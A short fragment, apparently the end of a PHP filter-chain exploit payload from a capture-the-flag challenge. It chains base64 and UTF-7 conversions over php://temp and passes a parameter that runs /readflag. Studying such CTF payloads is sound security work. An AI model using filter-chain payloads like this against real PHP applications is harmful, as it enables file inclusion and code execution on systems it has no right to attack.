decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.base64-
decode/resource=php://temp&0=/readflag
```
